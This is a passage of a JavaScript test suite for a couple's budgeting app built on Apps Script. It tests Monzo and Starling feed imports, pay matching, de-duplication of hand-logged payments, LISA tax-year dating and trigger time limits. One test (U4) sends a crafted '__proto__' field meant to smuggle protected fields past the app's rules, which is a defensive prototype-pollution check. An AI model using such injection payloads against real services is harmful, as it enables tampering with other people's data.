  const pay = grow(G, "exceptions").filter(r => /^x-s-pay-/.test(r.id) && r.action === "amount");
  ok("U1: the Space's side of a move is never a payment, nor a Space Budgie can't see", tx.length === 0, tx.map(r => [r.id, r.amount, r.note]));
  ok("U1: each move comes in once, from the main account's side (named by its Space or its category)", mv.length === 2 && mv.some(m => m.id === "bk-starling-sfi-u1-tofun" && m.from === "s-main" && m.to === "s-rent" && m.amount === 1900) && mv.some(m => m.id === "bk-starling-sfi-u1-back" && m.from === "s-rent" && m.to === "s-main" && m.amount === 10), mv.map(m => [m.id, m.from, m.to, m.amount]));
  ok("U1: a top-up of a Space isn't taken for the pay", pay.every(x => +x.amount === 2100), pay.map(x => [x.id, x.amount]));
  starling.feed = feed0;
}
{
  // U2: the pay is the money in that's most like it: not a Monzo top-up (is_load), not a pay-sized transfer from
  // savings two days before. And a later read that no longer covers the pay itself leaves the pay's amount alone,
  // rather than taking money in a couple of days after it for the pay
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = monzoData(planned).concat([
    mtx("tx_u2_topup", "2026-10-28", 235000, {is_load: true, description: "Top up", category: "general", time: "07:00:00"}),
    mtx("tx_u2_isa", "2026-10-27", 240000, {counterparty: {name: "CASH ISA PROVIDER"}, category: "transfers", time: "07:00:00"})
  ]);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const payX = () => grow(G, "exceptions").filter(r => /^x-e-pay-2026-10-29/.test(r.id) && r.action === "amount").map(r => +r.amount);
  ok("U2: a top-up or a transfer from savings isn't taken for the pay", JSON.stringify(payX()) === "[2390]", payX());
  ok("U2: the pay the bank saw is marked paid (so To do knows it has arrived)", grow(G, "exceptions").some(r => r.id === "x-e-pay-2026-10-29-bankpaid-ethan" && r.action === "paid"), grow(G, "exceptions").map(r => r.id));
  monzo.txns.push(mtx("tx_u2_later", "2026-10-31", 230000, {counterparty: {name: "A FRIEND"}, category: "general", time: "12:00:00"}));
  NOW = RealDate.parse("2026-12-03T12:00:00Z"); G.c.bankPoll();
  ok("U2: a read that doesn't reach back to the pay leaves its amount as it was", JSON.stringify(payX()) === "[2390]" && !G.call({key: G.kE, action: "bank.status"}).bank.lastError, payX());
}
{
  // U2b: money in the bank already marked as a planned income's receipt (the pay, naming its own bank payment) is never
  // brought in again as "other money in", even when a later read no longer takes it for the pay (here the pay was
  // changed to a much smaller amount since)
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const seen = grow(G, "exceptions").filter(r => /^x-e-pay-2026-10-29-bankpaid/.test(r.id) && !r.deleted);
  ok("U2b: (the pay is marked received, naming its bank payment)", seen.length === 1 && seen[0].bankId === "tx_pay", seen);
  G.call({key: G.kE, ops: [{op: "put", table: "income", row: {id: "e-pay", amount: 500}}]});
  NOW = RealDate.parse("2026-11-18T12:00:00Z"); G.c.bankPoll();
  const again = grow(G, "transactions").filter(r => r.bankId === "tx_pay" && r.deleted !== true && r.deleted !== "TRUE");
  ok("U2b: a received pay is never brought in again as other money in", again.length === 0, again);
}
{
  // U3: one bank login is one person's. A Monzo account or Starling account holder already connected for one of you
  // is turned away for the other (their payments would come in as the other's, for them to see)
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  G.call({key: G.kS, action: "bank.monzo.setClient", clientId: CLIENT_ID, clientSecret: SECRET.clientSecret});
  const st = new URL(G.call({key: G.kS, action: "bank.monzo.authUrl"}).url).searchParams.get("state");
  const n0 = reqs.length, html = G.c.doGet({parameter: {code: SECRET.code, state: st}}).getContent();
  ok("U3: Ethan's Monzo can't be connected for Sophie too", !G.env.userProps.BANK_TOKEN_sophie && /already connected/.test(html) && reqs.slice(n0).some(r => r.method === "post" && /\/oauth2\/logout$/.test(r.url)) && !grow(G, "transactions").some(r => r.person === "sophie" && /^bk-monzo-/.test(r.id)), html);
  ok("U3: and Ethan's connection is untouched", G.call({key: G.kE, action: "bank.status"}).bank.connected === true);
  const H = bankEnv();
  starling.identity[SECRET.starlingSpaces] = ["account-list:read", "balance:read", "transaction:read", "savings-goal:read", "space:read"];
  ok("U3: Sophie connects Starling", H.call({key: H.kS, action: "bank.starling.setToken", token: SECRET.starling}).ok);
  const e1 = H.call({key: H.kE, action: "bank.starling.setToken", token: SECRET.starling}), e2 = H.call({key: H.kE, action: "bank.starling.setToken", token: SECRET.starlingSpaces});
  ok("U3: her Starling (the same token, or another for the same account) can't be connected for Ethan", !e1.ok && !e2.ok && /already connected/.test(e2.error) && !H.env.userProps.BANK_TOKEN_ethan && !grow(H, "transactions").some(r => r.person === "ethan" && /^bk-starling-/.test(r.id)), {e1, e2});
  ok("V10: and the owner is told, as for Monzo", H.env.mail.some(m => /Ethan's bank connection/.test(m.subject) && /Starling account that's already connected/.test(m.body)), H.env.mail.map(m => m.body.slice(0, 80)));
}
{
  // U4: a change carrying a "__proto__" field (as JSON.parse gives it) can't slip in fields the rules skip, such as
  // the bank link, which only the bank feed sets
  const G = bankEnv();
  const body = JSON.parse('{"key":"' + G.kS + '","ops":[{"op":"put","table":"transactions","row":{"id":"t-u4","date":"2026-11-10","person":"sophie","amount":4,"budget":"s-food","__proto__":{"bankId":"tx_tesco","review":true,"splitHint":"half"}}},' +
    '{"op":"put","table":"transactions","row":{"id":"t-u4b","date":"2026-11-10","person":"sophie","amount":4,"__proto__":{"person":"ethan"}}}]}');
  const r = G.call(body), row = grow(G, "transactions").find(x => x.id === "t-u4"), rowB = grow(G, "transactions").find(x => x.id === "t-u4b");
  ok("U4: a __proto__ field is ignored", r.ok && row && !row.bankId && row.review !== true && !row.splitHint && rowB && rowB.person === "sophie", {r, row, rowB});
}
{
  // U5: one bank payment is a payment or a move, never both. A Moneybox payment read before there was a LISA or ISA
  // to put it in came in as a payment; once there is one, it becomes the move (the payment, not yet checked, goes),
  // and if the account goes again the move stays rather than the payment coming back beside it
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(t => {
    t.accounts = t.accounts.filter(a => a.id !== "e-lisa" && a.id !== "e-isa"); t.budgets = t.budgets.filter(b => b.id !== "e-lisa-b" && b.id !== "e-isa-b");
    t.goals = []; t.valuations = t.valuations.filter(v => v.account !== "e-lisa");
  });
  connectMonzo(G, {acc_00009main: "e-main"});
  const live = (t) => grow(G, t).filter(r => r.id === "bk-monzo-tx_moneybox" && r.deleted !== true);
  ok("U5: with nowhere to put it, the Moneybox payment is a payment", live("transactions").length === 1 && live("moves").length === 0);
  G.call({key: G.kE, ops: [{op: "put", table: "accounts", row: {id: "e-lisa9", owner: "ethan", name: "Lifetime ISA", kind: "lisa", order: 8}}]});
  NOW += 15 * 60000; G.c.bankPoll();
  ok("U5: once there's a LISA it's the move, and only the move", live("moves").length === 1 && live("moves")[0].to === "e-lisa9" && live("transactions").length === 0, {mv: live("moves").length, tx: live("transactions").length});
  G.call({key: G.kE, ops: [{op: "delete", table: "accounts", id: "e-lisa9"}]});
  NOW += 15 * 60000; G.c.bankPoll();
  ok("U5: and taking the LISA off again doesn't bring the payment back beside it", live("moves").length === 1 && live("transactions").length === 0, {mv: live("moves").length, tx: live("transactions").length});
}
{
  // U6: Apps Script gives a gmail account 90 minutes of trigger time a day, and the bank is read 96 times a day for
  // each of you. A read that brings back exactly what the last one did (same payments, same balances, same day, no
  // new settings) doesn't read every tab and save it all again; it still does once an hour, in case something in
  // the sheet changed what it should make of them
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const real = G.c.bankApply_; let applies = 0; G.c.bankApply_ = function () { applies++; return real.apply(this, arguments); };
  NOW += 15 * 60000; G.c.bankPoll(); const a1 = applies;
  NOW += 15 * 60000; G.c.bankPoll();
  const st = G.call({key: G.kE, action: "bank.status"}).bank;
  ok("U6: nothing new from the bank: the save step is skipped, and it still says when it last checked", applies === a1 && st.lastSync === NOW && st.connected && !st.lastError, {applies, a1, st: {lastSync: st.lastSync, NOW, err: st.lastError}});
  monzo.txns.push(mtx("tx_u6", "2026-11-17", -450, {merchant: merchant("Corner Shop", "groceries"), category: "groceries", time: "12:20:00"}));
  NOW += 15 * 60000; G.c.bankPoll();
  ok("U6: a new payment is saved straight away", applies === a1 + 1 && grow(G, "transactions").some(r => r.id === "bk-monzo-tx_u6"), applies);
  G.call({key: G.kE, ops: [{op: "put", table: "settings", row: {id: "ethan:bank.rule.corner shop", person: "ethan", key: "bank.rule.corner shop", value: "e-food-b"}}]});
  NOW += 15 * 60000; G.c.bankPoll();
  ok("U6: so is a read after a setting changed", applies === a1 + 2, applies);
  NOW += 15 * 60000; G.c.bankPoll(); NOW += 15 * 60000; G.c.bankPoll(); const a3 = applies;
  NOW += 61 * 60000; G.c.bankPoll();
  ok("U6: and it saves again at least once an hour anyway", a3 === a1 + 2 && applies === a3 + 1, {a3, applies});
  G.c.bankApply_ = real;
}
{
  // AUTO: payments file themselves. A shop with a rule is filed and done; one you filed before goes where you put it
  // last time; one nobody knows, paid by card from Main, goes to your everyday spending. All are counted straight away,
  // so nothing waits to be checked.
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = monzoData(planned).concat([
    mtx("tx_a1", "2026-11-16", -899, {merchant: merchant("Odd New Shop", "general"), category: "general"}),
    mtx("tx_a2", "2026-11-16", -450, {merchant: merchant("Corner Shop", "general"), category: "general"}),
    mtx("tx_a3", "2026-11-16", -1250, {merchant: merchant("Hardware Barn", "general"), category: "general"})]);
  const G = bankEnv(t => {
    t.settings.push({id: "ethan:bank.rule.corner shop", person: "ethan", key: "bank.rule.corner shop", value: "e-food-b"});
    t.transactions.push({id: "old-hw", date: "2026-11-02", person: "ethan", amount: 12, budget: "e-food-b", account: "e-main", note: "Hardware Barn", review: false});
  });
  connectMonzo(G, {acc_00009main: "e-main"});
  const one = id => grow(G, "transactions").find(r => r.id === "bk-monzo-" + id) || {};
  ok("AUTO: a shop nobody knows goes to everyday spending, counted straight away", one("tx_a1").budget === "e-fun" && one("tx_a1").review === true, one("tx_a1"));
  ok("AUTO: a shop with a rule is filed with nothing to check", one("tx_a2").budget === "e-food-b" && one("tx_a2").review === false, one("tx_a2"));
  ok("AUTO: a shop you filed before goes where you put it last time", one("tx_a3").budget === "e-food-b" && one("tx_a3").review === true, one("tx_a3"));
  const db = B.load(Object.fromEntries(["people", "accounts", "income", "bills", "budgets", "splits", "transfers", "transactions", "moves", "settlements", "loans", "goals", "valuations", "amounts", "exceptions", "settings", "meta"].map(t => [t, grow(G, t)])), "2026-11-17");
  ok("AUTO: a guess with a budget isn't something the monthly check calls a problem", !(B.checks ? B.checks(db, "ethan", "2026-11-17") : []).some(c => /Odd New Shop|Hardware Barn/.test(c.t || "")), B.checks ? B.checks(db, "ethan", "2026-11-17") : null);
}
{
  // AUTO2: a rule that points at a budget that has ended (a catch-up budget, say) doesn't file a payment into a budget
  // nothing counts any more: the shop is guessed again, from its history or the everyday budget, and stays a guess
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = monzoData(planned).concat([mtx("tx_b1", "2026-11-16", -700, {merchant: merchant("Gone Shop", "general"), category: "general"})]);
  const G = bankEnv(t => {
    t.budgets.push({id: "e-old-b", person: "ethan", name: "Old catch-up", amount: 50, mode: "daily", account: "e-main", start: "2026-10-26", end: "2026-11-01"});
    t.settings.push({id: "ethan:bank.rule.gone shop", person: "ethan", key: "bank.rule.gone shop", value: "e-old-b"});
  });
  connectMonzo(G, {acc_00009main: "e-main"});
  const one = grow(G, "transactions").find(r => r.id === "bk-monzo-tx_b1") || {};
  ok("AUTO2: a rule for a budget that has ended doesn't file into it unseen", one.budget !== "e-old-b" && one.review === true, one);
}
{
  // U7: Apps Script stops a run at 6 minutes, and nothing after that point happens: not the status, not counting the
  // failure. A first import whose saving is cut off like that every time (too much read in one go) would run every
  // minute for ever, using up the day's trigger time. The next run sees the last one never finished and reads less.
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const big = []; for (let i = 0; i < 1000; i++) big.push(mtx("tx_u7_" + String(i).padStart(4, "0"), B.addDays("2024-01-01", i), -(100 + i), {merchant: merchant("Corner Shop", "general"), category: "general"}));
  monzo.txns = big.concat(monzoData(planned));
  const G = bankEnv(); let killed = false, kills = 0;
  const kill = () => { killed = true; kills++; NOW += 6 * 60000; const e = new Error("Exceeded maximum execution time"); e.killed = true; throw e; };
  const ps0 = G.c.PropertiesService, frozen = (s) => new Proxy(s, {get: (t, k) => (k === "setProperty" || k === "deleteProperty") && killed ? () => {} : t[k]});
  G.c.PropertiesService = {getScriptProperties: () => frozen(ps0.getScriptProperties()), getUserProperties: () => frozen(ps0.getUserProperties())};
  const del0 = G.c.ScriptApp.deleteTrigger; G.c.ScriptApp.deleteTrigger = (t) => killed ? null : del0(t);
  const real = G.c.bankApply_; G.c.bankApply_ = function (p, data) { if (data.txns.length > 400) kill(); return real.apply(this, arguments); };
  const run = (f) => { try { f(); } catch (e) { if (!e.killed) throw e; } finally { killed = false; } };
  run(() => connectMonzo(G));
  let runs = 0, st = {};
  while (runs < 12 && G.env.triggers.some(t => t.getHandlerFunction() === "bankPendingImports")) { NOW += 60000; runs++; run(() => G.c.bankPendingImports()); }
  st = JSON.parse(G.env.props.BANK_STATUS_ethan);
  const got = grow(G, "transactions").filter(r => /^bk-monzo-tx_u7_/.test(r.id));
  ok("U7: a first import cut off part-way reads less next time and gets there", st.fullDone && got.length === 1000 && new Set(got.map(r => r.id)).size === 1000 && kills <= 3 && !st.runStart, {fullDone: st.fullDone, n: got.length, kills, runs, err: st.lastError});
  G.c.bankApply_ = real; G.c.PropertiesService = ps0; G.c.ScriptApp.deleteTrigger = del0;
}
{
  // U8: an id names one thing, whatever the tab, in every tab: a new payment, move or balance can't take an id another
  // tab uses either (and a new bill can't take a payment's), with the same answer as any other refusal
  const G = bankEnv(t => { t.transactions.push({id: "t-u8-pay", date: "2026-11-01", person: "ethan", amount: 3, budget: "e-fun", account: "e-main"}); });
  const r = G.call({key: G.kS, ops: [
    {op: "put", table: "transactions", row: {id: "e-rent", date: "2026-11-10", person: "sophie", amount: 1, budget: "s-food"}},
    {op: "put", table: "valuations", row: {id: "e-main", account: "s-main", date: "2026-11-10", amount: 1}},
    {op: "put", table: "bills", row: {id: "t-u8-pay", person: "sophie", name: "Odd", amount: 1, account: "s-main", unit: "month", on: "1", start: "2026-12-01"}},
    {op: "put", table: "moves", row: {id: "t-u8-pay", date: "2026-11-10", person: "sophie", from: "s-main", to: "s-rent", amount: 1}},
    {op: "put", table: "transactions", row: {id: "t-u8-mine", date: "2026-11-10", person: "sophie", amount: 1, budget: "s-food"}}
  ]});
  ok("U8: a new row in any tab can't take an id another tab uses (her own new payment still saves)", r.rejected.map(x => x.i).join() === "0,1,2,3" && r.applied.map(x => x.id).join() === "t-u8-mine" && r.rejected.every(x => /can't change that/.test(x.error)), r.rejected);
}

{
  // V1: a card payment shows in Monzo at once, so the bank feed often brings it in before it's logged by hand (or
  // before Peckish posts the shop). The one logged later is linked to it and the bank's copy goes, so it isn't counted
  // twice; one the payer already checked, or one the partner logged, is left alone. And the very next read does it
  // (the read isn't skipped as "nothing new")
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  // (one logged before the bank saw it, but at the wrong amount, so it sits above the bank's copy in the sheet)
  const G = bankEnv(t => { t.transactions.push({id: "app-v1b", date: "2026-11-17", person: "ethan", amount: 5, budget: "e-fun", account: "e-main", note: "Bakery", source: "app"}); });
  connectMonzo(G, {acc_00009main: "e-main"});
  monzo.txns.push(mtx("tx_v1b", "2026-11-17", -800, {merchant: merchant("Bakery Co", "eating_out"), category: "eating_out", time: "12:04:00"}), mtx("tx_v1", "2026-11-17", -1234, {merchant: merchant("Corner Shop", "groceries"), category: "groceries", time: "12:05:00", pending: true}),
    mtx("tx_v1pk", "2026-11-17", -3810, {merchant: merchant("Tesco", "groceries"), category: "groceries", time: "12:06:00"}),
    mtx("tx_v1ok", "2026-11-17", -700, {merchant: merchant("Cafe Nero", "eating_out"), category: "eating_out", time: "12:07:00"}),
    mtx("tx_v1s", "2026-11-17", -910, {merchant: merchant("Boots", "shopping"), category: "shopping", time: "12:08:00"}));
  NOW += 15 * 60000; G.c.bankPoll();
  const live = (id) => grow(G, "transactions").filter(r => (r.id === "bk-monzo-" + id || r.bankId === id) && r.deleted !== true);
  ok("V1: the bank brought them in first", ["tx_v1", "tx_v1pk", "tx_v1ok", "tx_v1s"].every(id => live(id).length === 1 && live(id)[0].id === "bk-monzo-" + id));
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "bk-monzo-tx_v1ok", review: false}}]});   // checked already
  G.call({key: G.kE, ops: [
    {op: "put", table: "transactions", row: {id: "app-v1", date: "2026-11-17", person: "ethan", amount: 12.34, budget: "e-food-b", account: "e-main", note: "Corner Shop milk", source: "app"}},
    {op: "put", table: "transactions", row: {id: "peckish-v1", date: "2026-11-17", person: "ethan", amount: 36, budget: "e-food-b", account: "e-main", note: "Tesco (Peckish)", source: "peckish"}},
    {op: "put", table: "transactions", row: {id: "app-v1ok", date: "2026-11-17", person: "ethan", amount: 7, budget: "e-fun", account: "e-main", note: "Cafe Nero", source: "app"}},
    {op: "put", table: "transactions", row: {id: "app-v1b", amount: 8}},
    {op: "put", table: "transactions", row: {id: "app-v1cash", date: "2026-11-17", person: "ethan", amount: 9.1, budget: "e-fun", account: "e-main", note: "Cash for the window cleaner", source: "app"}}]});
  G.call({key: G.kS, ops: [{op: "put", table: "transactions", row: {id: "s-v1", date: "2026-11-17", person: "sophie", amount: 9.1, budget: "s-food", account: "s-main", note: "Boots", source: "app"}}]});
  NOW += 15 * 60000; G.c.bankPoll();
  const hand = (id) => grow(G, "transactions").find(r => r.id === id);
  ok("V1: one logged by hand after the bank had it is linked, and the bank's copy goes", live("tx_v1").length === 1 && live("tx_v1")[0].id === "app-v1" && hand("app-v1").bankId === "tx_v1" && hand("bk-monzo-tx_v1").deleted === true, live("tx_v1"));
  ok("V1: so is a Peckish shop posted later (the bank's amount, still to check)", live("tx_v1pk").length === 1 && hand("peckish-v1").bankId === "tx_v1pk" && hand("peckish-v1").amount === 38.1 && hand("peckish-v1").review === true, live("tx_v1pk"));
  ok("V1: one logged later that doesn't name the same shop (cash of the same amount, say) is its own payment", !hand("app-v1cash").bankId && live("tx_v1s").length === 1 && live("tx_v1s")[0].id === "bk-monzo-tx_v1s");
  ok("V1: one already checked, and the partner's own, are left alone", live("tx_v1ok").length === 1 && live("tx_v1ok")[0].id === "bk-monzo-tx_v1ok" && !hand("app-v1ok").bankId && !hand("s-v1").bankId && live("tx_v1s")[0].id === "bk-monzo-tx_v1s");
  // the hold settles at a different amount: the linked one follows, and the bank's copy stays off
  const h = monzo.txns.find(t => t.id === "tx_v1"); h.settled = iso("2026-11-17", "23:00:00"); h.amount = -1299;
  NOW += 15 * 60000; G.c.bankPoll(); NOW += 61 * 60000; G.c.bankPoll();
  ok("V1: and stays linked when it settles", live("tx_v1").length === 1 && hand("app-v1").amount === 12.99 && hand("bk-monzo-tx_v1").deleted === true, live("tx_v1"));
  ok("V1: the bank's copy below the one you logged doesn't come back either", live("tx_v1b").length === 1 && live("tx_v1b")[0].id === "app-v1b" && hand("bk-monzo-tx_v1b").deleted === true, live("tx_v1b"));
}
{
  // V2: the LISA's £4,000 a year and its bonus go by tax year (6 April to 5 April). A Moneybox payment for a 1 April
  // payday that lands on 6 April is in the new tax year, so it's dated when it landed, not on payday
  freshMonzo(); NOW = RealDate.parse("2027-04-10T12:00:00Z");
  monzo.txns = [mtx("tx_v2pay", "2027-04-01", 240000, {counterparty: {name: "PAYROLL LTD"}, category: "income", time: "06:00:00"}),
    mtx("tx_v2mb", "2027-04-06", -30000, {counterparty: {name: "Moneybox"}, category: "savings", description: "MONEYBOX"}),
    mtx("tx_v2pay0", "2027-03-01", 240000, {counterparty: {name: "PAYROLL LTD"}, category: "income", time: "06:00:00"}),
    mtx("tx_v2mb0", "2027-03-03", -30000, {counterparty: {name: "Moneybox"}, category: "savings", description: "MONEYBOX"})];
  const G = bankEnv(t => { const pay = t.income.find(i => i.id === "e-pay"); pay.on = "1"; });
  connectMonzo(G, {acc_00009main: "e-main"});
  const mb = (id) => grow(G, "moves").find(m => m.id === "bk-monzo-" + id) || {};
  ok("V2: a payday LISA move that lands in the next tax year is dated when it landed", mb("tx_v2mb").key === "pay:2027-04-01:e-lisa" && mb("tx_v2mb").date === "2027-04-06", mb("tx_v2mb"));
  ok("V2: one in the same tax year is still dated on payday", mb("tx_v2mb0").key === "pay:2027-03-01:e-lisa" && mb("tx_v2mb0").date === "2027-03-01", mb("tx_v2mb0"));
  const L = B.lisa(B.load((() => { G.c.CACHE_ = {}; return G.c.allTables_(); })(), "2027-04-10"), "e-lisa", "2027-04-10");
  ok("V2: so it counts towards the new year's allowance", L.paidThisYear === 300, L.paidThisYear);
}
{
  // V3: a Space move or a Moneybox payment the bank later shows as reversed (a payment that bounced): the move the
  // bank feed made from it goes too, so the money isn't counted in the Space or the LISA
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); const feed0 = starling.feed.slice();
  const G = bankEnv(); G.call({key: G.kS, action: "bank.starling.setToken", token: SECRET.starling}); G.call({key: G.kS, action: "bank.map", extId: "goal-savings", account: "s-savings"});
  NOW += 15 * 60000; G.c.bankPoll();
  const gm = () => grow(G, "moves").find(m => m.id === "bk-starling-sfi-goal") || {};
  ok("V3: the Space move came in", gm().amount === 50 && gm().deleted !== true, gm());
  starling.feed = feed0.map(f => f.feedItemUid === "sfi-goal" ? Object.assign({}, f, {status: "REVERSED"}) : f);
  NOW += 15 * 60000; G.c.bankPoll();
  ok("V3: reversed, it goes", gm().deleted === true, gm());
  starling.feed = feed0;
}
{
  // V4: Monzo's description for a payment can be its reference, which whoever pays you (or you) types. Only a pot's
  // id is taken for a pot move: "pot_luck" is a payment, not a move to a pot that isn't there (which dropped it)
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = monzoData(planned).concat([mtx("tx_v4", "2026-11-10", -2500, {counterparty: {name: "SAM SMITH"}, description: "pot_luck", category: "general"}),
    mtx("tx_v4pot", "2026-11-11", -1000, {description: "pot_0000AbCdEfGh1234567", category: "savings"})]);
  monzo.pots = monzo.pots.concat([{id: "pot_0000AbCdEfGh1234567", name: "Holiday", balance: 1000, deleted: false}]);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main", pot_0000AbCdEfGh1234567: "e-car"});
  monzo.pots = monzo.pots.filter(x => x.id !== "pot_0000AbCdEfGh1234567");
  ok("V4: a payment whose reference starts pot_ is a payment", (grow(G, "transactions").find(r => r.id === "bk-monzo-tx_v4") || {}).amount === 25);
  ok("V4: a description that is a pot's id is still a pot move", (grow(G, "moves").find(r => r.id === "bk-monzo-tx_v4pot") || {}).to === "e-car");
}
{
  // V5: a Peckish shop the bank linked to a real payment, which Ethan then took off in Budgie: Peckish sending the shop
  // again (or taking it off on its side) doesn't bring the payment back; only Ethan's own Undo does
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = [mtx("tx_v5", "2026-11-14", -4312, {merchant: merchant("ALDI STORES 123", "groceries"), category: "groceries"}), mtx("tx_v5b", "2026-11-15", -2000, {merchant: merchant("Lidl", "groceries"), category: "groceries"})];
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const link = G.call({key: G.kE, action: "app.link", app: "peckish"}).link, pk = JSON.parse(Buffer.from(link.split("#connect=")[1], "base64url").toString()).k;
  const shop = (id, date, amount, note, extra) => ({op: "put", table: "transactions", row: Object.assign({id: id, date: date, person: "ethan", amount: amount, budget: "e-food-b", account: "", split: "", note: note, source: "peckish"}, extra || {})});
  G.call({key: pk, ops: [shop("t-pk-v5", "2026-11-14", 40, "Aldi (Peckish)"), shop("t-pk-v5b", "2026-11-15", 20, "Lidl (Peckish)")]});
  NOW += 60000; G.call({key: G.kE, action: "bank.syncNow"});
  const row = (id) => grow(G, "transactions").find(r => r.id === id) || {};
  ok("V5: linked", row("t-pk-v5").bankId === "tx_v5" && row("t-pk-v5b").bankId === "tx_v5b");
  G.call({key: G.kE, ops: [{op: "delete", table: "transactions", id: "t-pk-v5"}, {op: "delete", table: "transactions", id: "t-pk-v5b"}]});
  const again = G.call({key: pk, ops: [shop("t-pk-v5", "2026-11-14", 40, "Aldi (Peckish)", {deleted: false})]});
  ok("V5: Peckish sending the shop again doesn't bring back a payment Ethan took off", row("t-pk-v5").deleted === true, {again, row: row("t-pk-v5")});
  G.call({key: pk, ops: [{op: "delete", table: "transactions", id: "t-pk-v5b"}]});
  ok("V5: nor does Peckish taking it off on its side", row("t-pk-v5b").deleted === true, row("t-pk-v5b"));
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "t-pk-v5", deleted: false}}]});
  ok("V5: Ethan's own Undo still does", row("t-pk-v5").deleted === false, row("t-pk-v5"));
}
{
  // V6: a change the sheet couldn't save this time (a Google hiccup) is tried again on the next read: that read isn't
  // skipped as "nothing new", and a hold that couldn't be taken off is still watched
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = monzoData(planned).concat([mtx("tx_v6", "2026-11-16", -1500, {merchant: merchant("Corner Shop", "groceries"), category: "groceries", pending: true}),
    mtx("tx_v6h", "2026-11-05", -900, {merchant: merchant("Hotel", "holidays"), category: "holidays", pending: true})]);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const one = monzo.txns.find(t => t.id === "tx_v6"); one.settled = iso("2026-11-17", "08:00:00"); one.amount = -1750;
  monzo.txns = monzo.txns.filter(t => t.id !== "tx_v6h");   // the hold went, more than a week ago
  const real = G.c.applyOne_; let hiccups = 2;
  G.c.applyOne_ = function (p, op) { if (op && op.row && /tx_v6/.test(op.row.id) && hiccups-- > 0) throw new Error("Service Spreadsheets failed"); return real.apply(this, arguments); };
  NOW += 15 * 60000; G.c.bankPoll();
  const r = (id) => grow(G, "transactions").find(x => x.id === id) || {};
  ok("V6: the hiccup", r("bk-monzo-tx_v6").amount === 15 && r("bk-monzo-tx_v6h").deleted !== true && hiccups === 0, [r("bk-monzo-tx_v6").amount, r("bk-monzo-tx_v6h").deleted]);
  NOW += 15 * 60000; G.c.bankPoll();
  ok("V6: the next read, though it brings nothing new, saves what didn't go", r("bk-monzo-tx_v6").amount === 17.5 && r("bk-monzo-tx_v6h").deleted === true, [r("bk-monzo-tx_v6").amount, r("bk-monzo-tx_v6h").deleted]);
  G.c.applyOne_ = real;
}
{
  // V7: a first import read in parts: the part that stopped just after payday saw the pay; the next part, starting
  // there, has a pay-sized payment in two days later. It mustn't take the pay's place (it only looked like the pay
  // because the part that saw the pay was gone)
  freshMonzo(); NOW = RealDate.parse("2027-01-20T12:00:00Z");
  const hist = []; for (let i = 0; i < 99; i++) hist.push(mtx("tx_v7_" + String(i).padStart(3, "0"), B.addDays("2026-09-01", Math.floor(i / 2)), -300, {merchant: merchant("Cafe", "eating_out"), category: "eating_out"}));
  monzo.txns = hist.concat([mtx("tx_v7pay", "2026-10-29", 239000, {counterparty: {name: "PAYROLL LTD"}, category: "income", time: "06:00:00"}),
    mtx("tx_v7big", "2026-10-31", 200000, {counterparty: {name: "OLD SAVINGS CO"}, category: "general"}),
    mtx("tx_v7after", "2026-11-05", -500, {merchant: merchant("Cafe", "eating_out"), category: "eating_out"})]);
  const G = bankEnv(); G.c.BANK_MAX_PAGES_ = 1;   // a page a part, so it stops just after the pay
  connectMonzo(G); let n = 0;
  while (n++ < 6 && G.env.triggers.some(t => t.getHandlerFunction() === "bankPendingImports")) { NOW += 60000; G.c.bankPendingImports(); }
  const st = JSON.parse(G.env.props.BANK_STATUS_ethan), px = grow(G, "exceptions").find(x => x.id === "x-e-pay-2026-10-29-bank-ethan");
  ok("V7: read in parts", st.fullDone && n > 1 && !st.payCarry && grow(G, "transactions").some(r => r.id === "bk-monzo-tx_v7after"), {n, fullDone: st.fullDone});
  ok("V7: the pay the part before saw keeps its payday", px && px.amount === 2390, px);
  G.c.BANK_MAX_PAGES_ = 300;
}
{
  // V8: the 15-minute read goes through you both in one run, and stops starting new reads halfway through its time. A
  // first import still coming in can take most of that, so it goes last and the other one of you is still read
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); G.call({key: G.kS, action: "bank.starling.setToken", token: SECRET.starling});
  monzo.approved = false; connectMonzo(G); monzo.approved = true;   // Ethan's history hasn't come in yet
  const real = G.c.bankRun_; G.c.bankRun_ = function (p) { const r = real.apply(this, arguments); if (p === "ethan") NOW += 3 * 60000; return r; };
  NOW += 15 * 60000; const t0 = NOW; G.c.bankPoll();
  ok("V8: the one whose history is still coming in doesn't hold up the other's read", JSON.parse(G.env.props.BANK_STATUS_sophie).lastSync === t0 && JSON.parse(G.env.props.BANK_STATUS_ethan).fullDone === true);
  G.c.bankRun_ = real;
}
{
  // V9: after weeks without a read that worked (the bank kept failing, say), the next read goes back further than the
  // usual 35 days, so the payments from the start of the gap aren't lost
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); const feed0 = starling.feed.slice();
